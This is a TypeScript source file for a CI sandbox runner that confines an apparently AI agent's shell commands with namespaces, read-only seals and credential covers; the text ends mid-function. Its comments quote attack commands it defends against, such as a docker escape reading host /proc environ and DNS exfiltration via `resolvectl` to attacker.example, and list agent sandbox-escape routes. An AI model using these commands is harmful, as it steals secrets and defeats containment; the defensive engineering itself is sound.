/**
 * The namespace runner: how a sandboxed command is started.
 *
 * In CI every command runs in its own PID and mount namespaces (`unshare`, or `sudo unshare`
 * with a privilege drop back to the host's user), with the host's process table out of
 * reach, container and host-daemon sockets covered, `.git`, the PATH directories and the
 * host's own code sealed read-only (`seal.ts`), the runner's home made read-only with its
 * credentials hidden, credential files covered (`workspaceCredentials.ts`), a home of its own
 * (`home.ts`) and, unless the policy is `open`, a network namespace whose one route out is
 * the egress proxy (`network.ts`). Where CI cannot give it that, the command is refused,
 * never run on the host. Outside CI the command runs as plain `bash`.
 *
 * The runner needs a host (`setSandboxHost`, `host.ts`) before it starts anything. The
 * parameters that replaced product constants are its fields: `label` (the relay's start-up
 * error), `tempDir` / `requireTempDir` (the run's temp dir, which held the product's own
 * environment variable), `dataDirs` (the product's on-disk secret store, covered with a tmpfs),
 * `sealedPaths` and `hiddenPaths` (the agent harness's files and private directories),
 * `credentialEnv` (the product's credential pointers, hidden on top of the generic ones, which
 * the runner always hides itself) and `networkOptOutHint` (how a product's users opt out of
 * the allow-list, added to the refusal).
 */
import { type ChildProcess, type StdioOptions, spawn, spawnSync } from "node:child_process";
import { randomUUID } from "node:crypto";
import {
  closeSync,
  lstatSync,
  mkdtempSync,
  openSync,
  readFileSync,
  realpathSync,
  rmSync,
  type Stats,
  statSync,
  writeFileSync,
} from "node:fs";
import { constants as osConstants, tmpdir, userInfo } from "node:os";
import { dirname, isAbsolute, join, resolve } from "node:path";
import { setTimeout as sleep } from "node:timers/promises";
import { errorMessage } from "@arkwarden/core/errors";
import { log } from "@arkwarden/core/logger";
import { packageManagerBinDir } from "@arkwarden/core/packageManager";
import { isolatedGitEnv } from "./gitExec.ts";
import { privateHomeDirs, privateHomeEnv, shellHomeEnv } from "./home.ts";
import { getSandboxHost, hostCredentialEnv, requireHostTempDir } from "./host.ts";
import {
  announceOpenShellNetwork,
  egressBoundIdentity,
  egressBoundSocketPath,
  egressSocketDir,
  egressSocketIdentity,
  egressSocketPath,
  ensureEgressProxy,
  ensureScopedEgressProxy,
  netnsStartupScript,
  noteShellNetworkUnavailable,
  recordEgressSocket,
  shellNetworkPolicy,
  shellProxyEnv,
} from "./network.ts";
import {
  actionRootDirs,
  ancestorsOf,
  hideCommands,
  homeSealCommands,
  linkedToolDirs,
  privateHomeCommands,
  reenterCommand,
  SEAL_FAILED_STATUS,
  sealCommands,
  shSingleQuote,
  tempDirPathEntries,
  toolInstallDirs,
  within,
  writablePathDirs,
  writeToolOutputFile,
} from "./seal.ts";
import { trackChild, untrackChild } from "./subprocess.ts";
import { TRUSTED_PATH, trustedBinary } from "./trustedBinary.ts";
import { credentialCover } from "./workspaceCredentials.ts";

/**
 * Is this a CI run (GitHub Actions, Azure Pipelines, GitLab CI, or any runner that sets
 * `CI=true`)? The sandbox is enforced only there: outside CI a command runs as plain `bash`.
 */
export function isCiRun(): boolean {
  return (
    process.env.CI === "true" ||
    process.env.GITHUB_ACTIONS === "true" ||
    process.env.TF_BUILD?.toLowerCase() === "true" ||
    process.env.GITLAB_CI === "true"
  );
}

/**
 * Has the host asked that no command run unsandboxed (`SandboxHost.requireSandbox`)? False until
 * a host is set: nothing is started without one.
 */
function sandboxRequired(): boolean {
  try {
    return getSandboxHost().requireSandbox === true;
  } catch {
    return false;
  }
}

/** why a command was refused where the host requires the sandbox and the runner has none. */
const SANDBOX_REQUIRED_MESSAGE =
  "the sandbox is required (the host's requireSandbox) but this runner cannot give one (neither unshare nor sudo unshare works for this user, or the user is root), so the command was not run unsandboxed";

/** variables other CI services set that `isCiRun` does not look at, named in the warning when the sandbox is off. */
const UNRECOGNISED_CI_MARKERS = [
  "JENKINS_URL",
  "CODEBUILD_BUILD_ID",
  "TEAMCITY_VERSION",
  "BITBUCKET_BUILD_NUMBER",
  "bamboo_buildKey",
  "GO_PIPELINE_NAME",
] as const;

const DEFAULT_TIMEOUT_MS = 30_000;
const MIN_TIMEOUT_MS = 1_000;
const MAX_TIMEOUT_MS = 120_000;

/**
 * The foreground timeout the shell tool enforces. A `timeout` of 0 (or below)
 * would skip the in-namespace `timeout` wrapper, and under `sudo unshare` the
 * JavaScript timer cannot kill the root-owned group, so the command would run
 * unbounded. Clamp to at least one second; a missing or non-finite value takes
 * the default.
 */
export function resolveShellTimeout(requested: number | undefined): number {
  if (requested === undefined || !Number.isFinite(requested)) return DEFAULT_TIMEOUT_MS;
  return Math.min(Math.max(requested, MIN_TIMEOUT_MS), MAX_TIMEOUT_MS);
}

type SpawnParams = {
  command: string;
  env: Record<string, string | undefined>;
  cwd: string;
  stdio: StdioOptions;
  /** foreground timeout in ms. Under sudo-unshare it's enforced by a coreutils
   * `timeout` wrapping the command INSIDE the PID namespace (see spawnShell) —
   * the JS-side killProcessGroup can't reach that root-owned group. Omit for
   * background procs (they run until kill_background). */
  timeoutMs?: number;
  /** no network at all instead of the shell's allow-list (see `runSandboxed`) */
  offline?: boolean;
  /** the allow-list this command gets instead of the shell's (see `runSandboxed`) */
  egressHosts?: readonly string[];
  /** a home of its own for this command (see `runSandboxed`) */
  privateHome?: string;
  /**
   * bytes for the command's stdin. Under `sudo unshare` stdin is a file that holds the command's
   * environment and then these (`stdio[0]` is replaced); elsewhere the caller writes them to the pipe
   * it asked for in `stdio[0]`.
   */
  input?: Uint8Array;
};

export type SandboxMethod = "unshare" | "sudo-unshare" | "none";

/** cached result of sandbox capability check */
let detectedSandboxMethod: SandboxMethod | undefined;

/** get the current sandbox method (for testing/diagnostics) */
export function getSandboxMethod(): SandboxMethod {
  return detectSandboxMethod();
}

/** detect which sandbox method is available on this system */
function detectSandboxMethod(): SandboxMethod {
  if (detectedSandboxMethod !== undefined) {
    return detectedSandboxMethod;
  }

  // only attempt in CI environments - sandbox has overhead and is primarily for untrusted code;
  // a host that requires the sandbox has it wherever it can be had
  if (!isCiRun() && !sandboxRequired()) {
    detectedSandboxMethod = "none";
    const other = UNRECOGNISED_CI_MARKERS.filter((name) => process.env[name]);
    if (other.length > 0) {
      // a CI service this does not recognise: its commands would run unsandboxed, with the runner's
      // credentials, and nothing else says so
      log.warning(
        `sandbox disabled: this looks like a CI run (${other.join(", ")} is set) but not one the sandbox recognises (CI=true, GITHUB_ACTIONS, TF_BUILD or GITLAB_CI), so commands run unsandboxed; set CI=true to turn the sandbox on, or have the host set requireSandbox to refuse any command it cannot sandbox`,
      );
    } else {
      log.debug("sandbox disabled (not a CI run)");
    }
    return "none";
  }

  // every program the sandbox runs is found in a directory only root can change and
  // run by absolute path (see trustedBinary.ts): a method whose programs are
  // not all there is not available, rather than quietly falling back to PATH
  const plain = launcherPrograms(UNSHARE_PROGRAMS);
  const privileged = launcherPrograms(SUDO_UNSHARE_PROGRAMS);

  // Not as root, by either method. The seals are mounts made inside the namespace and held
  // by dropping privileges afterwards: unprivileged `unshare` has no drop at all, and the
  // `sudo` method drops to the host's own uid, which for root is root (`setpriv
  // --reuid=0` changes nothing), so a command could umount every seal and bind mount below
  // and remount the checkout read-write. Dropping to another user instead would leave the
  // command unable to write the root-owned checkout, so a root host has no sandbox, and CI
  // refuses to start a shell, as it does where the programs are missing.
  if (userInfo().uid === 0) {
    detectedSandboxMethod = "none";
    log.info(
      "sandbox: not available as root (there is no unprivileged user to drop to that can still write the checkout, so the seals could be undone from inside); run the job as a non-root user",
    );
    return "none";
  }
  // sudo unshare first (works on GHA runners), the method whose seals hold. The probe runs the
  // same privilege drop the sandbox will use (`setpriv`, below), so a host without it is "no
  // sandbox" rather than one that fails at the first command.
  if (privileged) {
    try {
      const result = spawnSync(
        privileged.sudo,
        [
          privileged.unshare,
          "--pid",
          "--fork",
          "--mount-proc",
          privileged.setpriv,
          ...dropPrivilegesArgs(userInfo().uid, userInfo().gid),
          "true",
        ],
        { timeout: 5000, stdio: "ignore", env: {} },
      );
      if (result.status === 0) {
        detectedSandboxMethod = "sudo-unshare";
        log.debug("PID namespace isolation enabled (sudo unshare)");
        return "sudo-unshare";
      }
    } catch {
      // fall back to the unprivileged method
    }
  }

  // Only when sudo unshare is not available: unprivileged `unshare` has no privilege drop, so
  // a command keeps CAP_SYS_ADMIN in its namespace and could umount every seal (see
  // `sandboxInvocation`). For a non-root user the probe can only succeed where the process
  // already holds that capability (a privileged container, file capabilities on `unshare`).
  if (plain) {
    try {
      const result = spawnSync(plain.unshare, ["--pid", "--fork", "--mount-proc", "true"], {
        timeout: 5000,
        stdio: "ignore",
        env: { PATH: TRUSTED_PATH },
      });
      if (result.status === 0) {
        detectedSandboxMethod = "unshare";
        log.warning(
          "sandbox: using unprivileged unshare because sudo unshare is not available; it has no privilege drop, so a command keeps CAP_SYS_ADMIN in its namespace and can undo the read-only seals. Run the job where `sudo unshare` works to have them hold",
        );
        return "unshare";
      }
    } catch {
      // no sandbox available
    }
  }

  detectedSandboxMethod = "none";
  log.info("PID namespace isolation not available");
  return "none";
}

/**
 * What the dropped shell runs first under `sudo unshare`: it reads the command's environment from
 * its stdin and exports it. Entries are `NAME=value` each ended by a NUL, which neither a name nor
 * a value can hold, and the list ends with an empty entry, so a stream that was cut short is told
 * from a complete one and the command is not started with part of its environment. `read` leaves
 * the offset of a file just past what it took, so what follows the terminator is the command's own
 * stdin; with none (`keepStdin` false) stdin is closed over to `/dev/null` once the environment
 * is read, as it was before the environment came this way. The loop variables are unset again
 * before the command runs.
 */
function envReader(keepStdin: boolean): string {
  return (
    "__sbx_env_done=; while IFS= read -r -d '' __sbx_env_entry; do " +
    '[ -n "$__sbx_env_entry" ] || { __sbx_env_done=1; break; }; ' +
    'export -- "$__sbx_env_entry" 2>/dev/null; done; ' +
    '[ -n "$__sbx_env_done" ] || { echo "the sandbox could not read the environment of the command, so it was not started" >&2; exit ' +
    SEAL_FAILED_STATUS +
    "; }; unset __sbx_env_entry __sbx_env_done; " +
    (keepStdin ? "" : "exec 0</dev/null; ")
  );
}

/**
 * A file holding `data`, opened for reading from its start and already unlinked, so the data is
 * reachable only through the descriptor: no path is left for another process to open, and nothing
 * remains if the host dies. The caller closes it. It is handed to the launcher as its stdin in
 * place of the pipe node would make, which is a socket pair, and `bash` takes a socket on stdin
 * for a remote shell daemon's and then reads `~/.bashrc`, as whoever it runs as.
 */
function openUnlinkedFile(data: Uint8Array): number {
  const path = join(launchStdinDir(), randomUUID());
  try {
    writeFileSync(path, data, { flag: "wx", mode: 0o600 });
    return openSync(path, "r");
  } finally {
    rmSync(path, { force: true });
  }
}

/** the directory the launch files are made in, and the `dev:ino` it was made with. */
let stdinDir: { path: string; id: string } | undefined;

/**
 * The one directory the launch files are made in. Every launch covers it with an empty tmpfs
 * (see `stdinDirCover`), the first one included, so no sandboxed command ever sees a file that
 * holds another command's environment, not even for the moment it has a name. Made once per
 * process, before the first command starts. Throws when the path no longer names that
 * directory: commands already running cover the one that was made, not a replacement.
 */
function launchStdinDir(): string {
  if (stdinDir === undefined) {
    const path = mkdtempSync(join(tmpdir(), "sbx-stdin-"));
    stdinDir = { path, id: directoryId(path) };
    process.once("exit", () => {
      try {
        rmSync(path, { recursive: true, force: true });
      } catch {
        // best effort: it is empty
      }
    });
  } else if (directoryId(stdinDir.path) !== stdinDir.id) {
    throw new Error(
      `the sandbox's launch directory ${stdinDir.path} was replaced; refusing to start a command`,
    );
  }
  return stdinDir.path;
}

function directoryId(path: string): string {
  const stat = lstatSync(path);
  if (!stat.isDirectory()) {
    throw new Error(`the sandbox's launch directory ${path} is not a directory`);
  }
  return `${stat.dev}:${stat.ino}`;
}

/**
 * Cover the launch directory inside the command's namespace. Each directory above it is bound
 * onto itself first, so none can be renamed away from under the path. A launch that cannot
 * make the cover does not start.
 */
function stdinDirCover(bins: { mount: string }): string {
  const dir = launchStdinDir();
  const mount = shSingleQuote(bins.mount);
  const lineage = ancestorsOf(dir).map((parent) => {
    const q = shSingleQuote(parent);
    return `[ -d ${q} ] && ${mount} --rbind ${q} ${q} 2>/dev/null;`;
  });
  return [...lineage, `${mount} -t tmpfs tmpfs ${shSingleQuote(dir)} || exit 125;`].join(" ");
}

/** `use` with a descriptor over `data` (see {@link openUnlinkedFile}), closed after. */
function withStdinFile<T>(data: Uint8Array, use: (fd: number) => T): T {
  const fd = openUnlinkedFile(data);
  try {
    return use(fd);
  } finally {
    closeSync(fd);
  }
}

/** names already warned about, so a variable the shell cannot carry is named once. */
const uncarriedNames = new Set<string>();

/**
 * The command's environment as the stream `envReader` reads. A name that is not a shell
 * identifier (`INPUT_MAX-ITERATIONS`) cannot be exported by a shell, and a value with a NUL
 * cannot be an environment value at all: both are left out, and the name (never the value) is
 * logged once.
 */
function environmentStream(env: Record<string, string | undefined>): Buffer {
  const entries: string[] = [];
  const left: string[] = [];
  for (const [name, value] of Object.entries(env)) {
    if (value === undefined) continue;
    if (!/^[A-Za-z_][A-Za-z0-9_]*$/.test(name) || value.includes("\0")) {
      if (!uncarriedNames.has(name)) {
        uncarriedNames.add(name);
        left.push(name);
      }
      continue;
    }
    entries.push(`${name}=${value}\0`);
  }
  if (left.length > 0) {
    log.warning(
      `sandbox: not passed to the sandboxed command, because a shell cannot export a variable of that name or value: ${left.join(", ")}`,
    );
  }
  return Buffer.from(`${entries.join("")}\0`, "utf8");
}

/** the programs each sandbox method is made of. */
const UNSHARE_PROGRAMS = ["unshare", "bash", "mount", "umount", "stat"] as const;
const SUDO_UNSHARE_PROGRAMS = [
  "sudo",
  "env",
  "unshare",
  "bash",
  "setpriv",
  "timeout",
  "mount",
  "umount",
  "stat",
] as const;

/**
 * The absolute paths of `names`, each from a root-controlled directory, or undefined when
 * one is missing (named in the log once). Resolved once per process.
 */
function launcherPrograms<const N extends string>(
  names: readonly N[],
): Record<N, string> | undefined {
  const found = {} as Record<N, string>;
  const missing: string[] = [];
  for (const name of names) {
    const path = trustedBinary(name);
    if (path) found[name] = path;
    else missing.push(name);
  }
  if (missing.length > 0) {
    log.debug(
      `sandbox method unavailable: ${missing.join(", ")} not found in a root-owned directory (${TRUSTED_PATH})`,
    );
    return undefined;
  }
  return found;
}

// strip inherited proc mount that sits underneath --mount-proc's overlay.
// --mount-proc mounts fresh proc on top, but `umount /proc` peels it off and exposes the
// host's proc with all host PIDs — allowing /proc/<pid>/environ exfiltration.
// unmounting until nothing is left removes every layer (`-R` takes a layer's own
// submounts, such as binfmt_misc, with it; a plain double umount stopped at the first
// layer that was busy and left the host's proc underneath), then a clean mount gives only
// sandbox PIDs. on unprivileged systems where umount fails, --mount-proc still provides
// isolation (the agent also can't umount in that case).
function procCleanup(bins: { mount: string; umount: string }): string {
  const umount = shSingleQuote(bins.umount);
  const mount = shSingleQuote(bins.mount);
  return `for _ in 1 2 3 4 5 6 7 8; do ${umount} -R /proc 2>/dev/null || break; done; ${mount} -t proc proc /proc 2>/dev/null;`;
}

// block container-runtime sockets that would otherwise grant a PID-namespace
// escape: `docker run --pid=host --privileged busybox cat /proc/<pid>/environ`
// reads the parent host process's env (which contains user secrets) even
// though the sandbox itself is unsharing PIDs. GHA `ubuntu-latest` puts the
// `runner` user in the `docker` group by default, so the socket is reachable
// without sudo. bind-mounting /dev/null on top inside the sandbox's mount
// namespace makes the socket unreachable from sandboxed shells without
// touching the host runner (so it doesn't break user workflow steps that
// run before/after the host and legitimately need docker). same trick for
// podman/containerd/cri-o sockets — all silent-fail if the path is missing.
const CONTAINER_SOCKETS = [
  "/var/run/docker.sock",
  "/run/docker.sock",
  "/var/run/podman/podman.sock",
  "/run/podman/podman.sock",
  "/run/containerd/containerd.sock",
  "/var/run/crio/crio.sock",
];

/**
 * Hide every egress proxy's socket from a sandboxed command except its own. A unix socket
 * crosses network namespaces and all of the run's proxies listen in one directory, as the
 * user the commands run as, so a command with a narrow allow-list could otherwise connect
 * to the socket of a proxy with a wider one. Inside the command's mount namespace this
 * binds `socketPath` (the one proxy it was given, if any) onto the mountpoint the relay
 * connects to, then covers the whole directory with an empty tmpfs. The bind comes
 * first, while the socket is still visible, and survives the cover. A proxy started later is in a
 * directory the command no longer sees. The launch fails (status 125, as a seal that did not
 * take does) when a check or either mount could not be made.
 */
export function proxySocketCover(
  bins: { mount: string; stat: string },
  socketPath?: string,
): string {
  const dir = shSingleQuote(egressSocketDir());
  const mount = shSingleQuote(bins.mount);
  const cover = `${mount} -t tmpfs tmpfs ${dir} || exit 125;`;
  if (socketPath === undefined) return cover;
  return `${egressBindScript(bins, egressBoundSocketPath(), egressBoundIdentity(), socketPath)}${cover}`;
}

/**
 * The root-side steps that bind `socketPath` onto `bound`.
 *
 * Both paths sit where the sandboxed command's own user can write, and no directory is out
 * of that user's reach: the command runs as the host's uid under both launch methods, so
 * a file cannot be made safe by where it is, only by being checked as the very file the
 * host made. Any process of that user outside this namespace (one an earlier command or
 * step left behind) can swap either path at any moment, so nothing is trusted by name:
 *
 *  - The mountpoint is looked up exactly once. It is opened read-only (`<` never creates or
 *    truncates, so a link swapped in before the open cannot make root create or change a
 *    file; a FIFO swapped in can only stall this one command until its step times out, which
 *    its own user could do anyway), and the handle is then checked: it is a regular file,
 *    the path is not a link and still names it, and it is `mountpointId`, the file the run
 *    made. A path swapped before the open, or one swapped for any other file at all (even a
 *    regular one the swapper owns), leaves the handle on a file that is not the run's, and
 *    the launch fails. The bind is made onto the handle (`-c`: mount must not resolve it
 *    back to a path), so a swap after the open moves nothing.
 *  - The socket is a source that `mount` can only resolve by name, so it is checked on both
 *    sides of the mount: it is not a link and is the file the host recorded for it (see
 *    `recordEgressSocket`) before, and what the mountpoint serves afterwards is that same
 *    file. A swap that lands in between binds the wrong socket, and the second check fails
 *    the launch rather than leaving it there.
 *
 * "The file the run made" is `device:inode` (`stat -c %d:%i`) and the type the host saw (a
 * socket for a proxy; a regular file for the capability probe's stand-in). A freed inode
 * number can be handed to the next file made, so the host keeps each recorded inode from
 * being freed for the run: it holds the mountpoint open, and a proxy's listening socket pins
 * its own, so a path unlinked and made again is a new inode, never the recorded one. (Neither
 * file sits where the host's user cannot change it; the open files are what protect them.)
 * Where `stat` cannot print it, nothing matches and the launch fails.
 */
export function egressBindScript(
  bins: { mount: string; stat: string },
  boundPath: string,
  mountpointId: string,
  socketPath: string,
): string {
  const recorded = egressSocketIdentity(socketPath);
  if (!mountpointId || recorded === undefined) {
    throw new Error(
      "the shell's network proxy socket was not made by this run; refusing to bind it",
    );
  }
  const socketId = recorded.identity;
  const typeTest = recorded.socket ? "-S" : "-f";
  const mount = shSingleQuote(bins.mount);
  const idOf = (path: string, follow: boolean) =>
    `"$(${shSingleQuote(bins.stat)} ${follow ? "-L " : ""}-c %d:%i ${path})"`;
  const bound = shSingleQuote(boundPath);
  const socket = shSingleQuote(socketPath);
  return [
    `[ -f ${bound} ] && [ ! -L ${bound} ] || exit 125;`,
    `exec 9<${bound} || exit 125;`,
    `[ ! -L ${bound} ] && [ ${bound} -ef /dev/fd/9 ] && [ -f /dev/fd/9 ] || exit 125;`,
    `[ ${idOf("/dev/fd/9", true)} = ${shSingleQuote(mountpointId)} ] || exit 125;`,
    `[ ! -L ${socket} ] && [ ${typeTest} ${socket} ] && [ ${idOf(socket, false)} = ${shSingleQuote(socketId)} ] || exit 125;`,
    `${mount} -c --bind ${socket} /dev/fd/9 || exit 125;`,
    `[ ${idOf(bound, true)} = ${shSingleQuote(socketId)} ] || exit 125;`,
    "exec 9<&-; ",
  ].join(" ");
}

function socketCleanup(bins: { mount: string }): string {
  const mount = shSingleQuote(bins.mount);
  return [
    ...CONTAINER_SOCKETS.map((path) => `${mount} --bind /dev/null ${path} 2>/dev/null;`),
    hostDaemonSocketCleanup(mount),
    sshAgentSocketCleanup(mount),
  ].join(" ");
}

// an ssh-agent an earlier step left running signs as the user for whoever can connect to its
// socket, so dropping SSH_AUTH_SOCK from the environment is not enough. The socket the host
// points at must be covered (the launch fails otherwise); the ones found where ssh-agent makes
// them (/tmp, TMPDIR, and ~/.ssh/agent since OpenSSH 10.1) are covered too. The directory
// that holds each is bound onto itself first, so it cannot be renamed out of sight of the
// next launch.
function sshAgentSocketCleanup(mount: string): string {
  const cover = (socket: string) =>
    `d="\${${socket}%/*}"; ${mount} --rbind "$d" "$d" 2>/dev/null; ${mount} --bind /dev/null "$${socket}" 2>/dev/null`;
  const globs = [...new Set(["/tmp", tmpdir()])].map(
    (dir) => `${shSingleQuote(dir)}/ssh-*/agent.*`,
  );
  // the runner's home, not `$HOME`: the launcher runs as root, often with no environment
  const home = process.env.HOME;
  if (home && isAbsolute(home)) globs.push(`${shSingleQuote(join(home, ".ssh", "agent"))}/*`);
  const found = `shopt -s nullglob; for s in ${globs.join(" ")}; do [ -S "$s" ] && { ${cover("s")}; }; done; shopt -u nullglob;`;
  const named = process.env.SSH_AUTH_SOCK;
  if (!named || !isAbsolute(named)) return found;
  return `a=${shSingleQuote(named)}; if [ -S "$a" ]; then ${cover("a")} || exit 125; fi; ${found}`;
}

// the other host daemons whose unix sockets are reachable from the shell. A unix socket
// belongs to the filesystem, not to a network namespace, so the shell's own network
// namespace (see network.ts) does not cut it off from them, and each is a way past
// the egress allow-list or off the runner:
//
//   - systemd-resolved's varlink socket (`/run/systemd/resolve/io.systemd.Resolve`, world
//     connectable on Ubuntu runners): `resolvectl query <data>.attacker.example` makes the
//     HOST's resolver ask the attacker's name server, DNS exfiltration the proxy never sees
//   - the D-Bus system bus (`/run/dbus/system_bus_socket`) and the per-user buses and
//     private systemd sockets under `/run/user`, which reach resolved, systemd and
//     whatever else the host registered there
//   - `/run/systemd/private` and the journal sockets, the rest of what is under
//     `/run/systemd`
//   - nscd (`/var/run/nscd/socket`, `/run/nscd/socket`), which resolves host names for
//     any client that asks
//
// every socket found under those directories is covered with /dev/null, the way the
// container sockets above are, so connecting fails. Only sockets are covered: the stub
// resolver config under `/run/systemd/resolve` stays readable, because a shell that keeps
// the host's network (an `open` policy) still resolves names through it. Silent when
// a directory is missing; `globstar` does not follow symlinks.
const HOST_DAEMON_SOCKET_DIRS = [
  "/run/systemd",
  "/run/dbus",
  "/run/nscd",
  "/var/run/nscd",
  "/run/user",
];

function hostDaemonSocketCleanup(mount: string): string {
  const globs = HOST_DAEMON_SOCKET_DIRS.map((dir) => `${dir}/**`).join(" ");
  return `shopt -s nullglob globstar; for s in ${globs}; do [ -S "$s" ] && ${mount} --bind /dev/null "$s" 2>/dev/null; done; shopt -u nullglob globstar;`;
}

// extend the mount-namespace isolation that PROC_CLEANUP and SOCKET_CLEANUP
// already establish. these mounts hide the host's on-disk secrets, block
// env-injection into subsequent workflow steps, and make git's code-execution
// config read-only inside the bash subprocess.
//
//   1. a tmpfs over each of the host's `dataDirs` — the on-disk secrets the
//      host keeps there are read by its own processes outside this namespace;
//      bash sees an empty tmpfs. mkdir -p the path first so the tmpfs always
//      engages — without that, a run that has not bootstrapped the dir yet has
//      no mountpoint, and `mount -t tmpfs` would silent-fail. precreate keeps
//      the overlay active for any secret that lands there later, whichever
//      install path created it.
//   2. tmpfs over $RUNNER_TEMP/_runner_file_commands/ — anything bash writes
//      to $GITHUB_ENV / $GITHUB_PATH / $GITHUB_OUTPUT / $GITHUB_STATE lands in
//      a per-namespace tmpfs that the GHA runner never sees. the host process
//      writes its outputs and state outside the namespace, so legitimate
//      outputs are unaffected. requires RUNNER_TEMP to be set.
//   3. self-bind + remount-ro on the ENTIRE <repoRoot>/.git directory.
//      A blanket ro-bind is free: nothing legitimately writes .git from
//      bash (the host's own git runs OUTSIDE this namespace, so it's
//      unaffected). It robustly covers every code-exec surface an enumerated
//      list would miss — .git/config, .git/config.worktree,
//      .git/modules/*/config (all carry core.hooksPath / filter / alias /
//      credential.helper exec vectors), plus .git/hooks/* and
//      .git/info/attributes. Prevents agent-planted git filters / hooks from
//      firing in downstream workflow steps, whose `git` invocations do not
//      override them. CONSEQUENCE: .git/info/exclude (a legit per-repo ignore
//      file) is read-only too — accepted. Does not cover `~/.gitconfig` or
//      `/etc/gitconfig`: both are outside the repo bind set by design.
//
// these mounts run as root inside the namespace (before `exec setpriv` drops
// to runner). the drop sets no_new_privs and clears the supplementary groups
// (see dropPrivilegesArgs), so the runner user cannot get root back with
// `sudo` and cannot undo a mount from inside the namespace either. (`su -p`
// would leave passwordless sudo working: `sudo umount` on any of these would
// undo them, and the docker socket bind would be the same one command away.)
//
// in the unprivileged-unshare path (Docker --privileged test environments),
// the user retains CAP_SYS_ADMIN inside the user namespace and could
// `umount` these. production uses sudo-unshare where the drop seals them.
//
// repoDir is interpolated by the host process from resolveRepoRoot() —
// NOT $PWD — because the spawn's cwd is agent-controllable via a working
// directory AND the host's process.cwd() may have been chdir'd into a
// subdirectory. using either would let the agent bypass the .git/* binds.
// resolveRepoRoot pins the actual repo root once via $GITHUB_WORKSPACE or
// `git rev-parse`.
//
//   4. the host's own files in the run's temp dir (`sealedPaths`, created
//      first by the host where they must be sealed even when empty), the
//      package-manager shim dir and every other PATH entry under the temp dir,
//      every writable directory on PATH, the pipx tool installs, and the
//      host's own root (a CI action checkout with node_modules) are bound
//      read-only too, with each ancestor directory bound onto itself so none of
//      them can be renamed away and rebuilt (see seal.ts). A supervising process
//      executes the host's scripts with its full environment, and the host's
//      own unsandboxed spawns find `git`, `sudo` and the rest on PATH, so a
//      command in the sandbox that could rewrite or plant them would run its
//      code with the run's secrets. The host's `hiddenPaths` are covered with
//      an empty tmpfs instead: what is in them must not even be read.
//
//      paths are interpolated HERE rather than read from a variable inside the
//      sandbox: the host's temp-dir variable need not be on the environment
//      allow-list, so in restricted mode it would expand to empty and the mount
//      would silently no-op in the one tier it exists to protect.
//      `$RUNNER_TEMP` above is safe only because `RUNNER_TEMP` is on the allowlist.
function buildFsMounts(repoDir: string, bins: { mount: string }): string {
  // shell-escape via single-quote wrap. repoDir paths in practice are GHA
  // workspace paths (no quotes), but the escape keeps us correct against
  // arbitrary user-configured workspaces.
  const mount = shSingleQuote(bins.mount);
  const host = getSandboxHost();
  const tempDir = host.tempDir();
  const workspaces = [repoDir, ...(tempDir ? [tempDir] : [])];
  // first: the host may create what it seals (a path must exist to be sealed), and throws
  // to refuse the launch when one cannot be made safe
  const hostSealed = tempDir ? [...(host.sealedPaths?.(tempDir) ?? [])] : [];
  const sealed = [
    `${repoDir}/.git`,
    ...hostGitPaths(),
    ...(tempDir
      ? [
          packageManagerBinDir(tempDir),
          ...hostSealed,
          ...tempDirPathEntries(process.env.PATH, tempDir),
        ]
      : []),
    ...writablePathDirs(process.env.PATH, workspaces),
    ...toolInstallDirs(
      {
        PIPX_HOME: process.env.PIPX_HOME,
        PIPX_BIN_DIR: process.env.PIPX_BIN_DIR,
        RUNNER_TOOL_CACHE: process.env.RUNNER_TOOL_CACHE,
      },
      workspaces,
    ),
    ...linkedToolDirs(process.env.PATH, workspaces, process.env.HOME),
    ...actionRootDirs(process.env.GITHUB_ACTION_PATH, process.argv[1], workspaces),
  ];
  return [
    ...(host.dataDirs ?? []).flatMap((dir) => {
      const q = shSingleQuote(dir);
      return [`mkdir -p ${q} 2>/dev/null;`, `${mount} -t tmpfs tmpfs ${q} 2>/dev/null;`];
    }),
    `[ -n "$RUNNER_TEMP" ] && [ -d "$RUNNER_TEMP/_runner_file_commands" ] && ${mount} -t tmpfs tmpfs "$RUNNER_TEMP/_runner_file_commands" 2>/dev/null;`,
    sealCommands(sealed, bins.mount),
    // a host's private directories (a script there carries a live token): hidden, not just
    // read-only; the host's own processes run outside this namespace and still read them
    tempDir ? hideCommands(host.hiddenPaths?.(tempDir) ?? [], bins.mount) : "",
    // after the seals, so the read-only mounts below the home survive in its copy
    homeSealCommands(process.env.HOME, workspaces, bins.mount, host.homeCredentialPaths),
    // after the home, so the covers sit on top of its mounts (workspaceCredentials.ts): the
    // generic cover always, with the host's own pointers added to it, never in place of it
    credentialCover(
      hostCredentialEnv().pointers,
      host.runnerCredentialFiles,
    ).credentialHideCommands(process.env, workspaces, bins.mount),
  ]
    .filter(Boolean)
    .join(" ");
}

/** a repository found by looking at the file system: its top, and every git directory it uses. */
type FoundRepository = { top: string; gitPaths: string[] };

/**
 * Every repository from `start` up to the file system root, nearest first, found WITHOUT
 * running git: a `.git` directory is itself the git directory; a `.git` file (a worktree, a
 * submodule) names it on a `gitdir:` line, relative to the file, and that directory's
 * `commondir` file, if any, names the repository it shares its config and hooks with.
 * A `.git` that exists but cannot be followed throws: sealing nothing there would leave its
 * config and hooks writable from the shell.
 */
function findRepositories(start: string): FoundRepository[] {
  const found: FoundRepository[] = [];
  let dir = resolve(start);
  for (;;) {
    const dotGit = join(dir, ".git");
    const stat = statOrUndefined(dotGit);
    if (stat?.isDirectory()) {
      found.push({ top: dir, gitPaths: [dotGit] });
    } else if (stat) {
      const gitDir = readGitFile(dotGit);
      const gitPaths = [dotGit, gitDir];
      const common = readOptionalFile(join(gitDir, "commondir"))?.trim();
      if (common) gitPaths.push(resolve(gitDir, common));
      found.push({ top: dir, gitPaths });
    }
    const parent = dirname(dir);
    if (parent === dir) return found;
    dir = parent;
  }
}

function statOrUndefined(path: string): Stats | undefined {
  try {
    return statSync(path);
  } catch (error) {
    const code = (error as NodeJS.ErrnoException).code;
    if (code === "ENOENT" || code === "ENOTDIR") return undefined;
    throw new Error(
      `cannot tell whether ${path} is a git directory (${errorMessage(error)}); refusing to start the shell with it unsealed`,
    );
  }
}

function readOptionalFile(path: string): string | undefined {
  try {
    return readFileSync(path, "utf-8");
  } catch {
    return undefined;
  }
}

/** the directory a `.git` file points at; throws when it names none that exists. */
function readGitFile(dotGit: string): string {
  const line = readOptionalFile(dotGit)
    ?.split("\n")
    .map((l) => l.trim())
    .find((l) => l.startsWith("gitdir:"));
  const target = line?.slice("gitdir:".length).trim();
  if (!target) {
    throw new Error(
      `${dotGit} is not a git directory or a gitdir file; refusing to start the shell with it unsealed`,
    );
  }
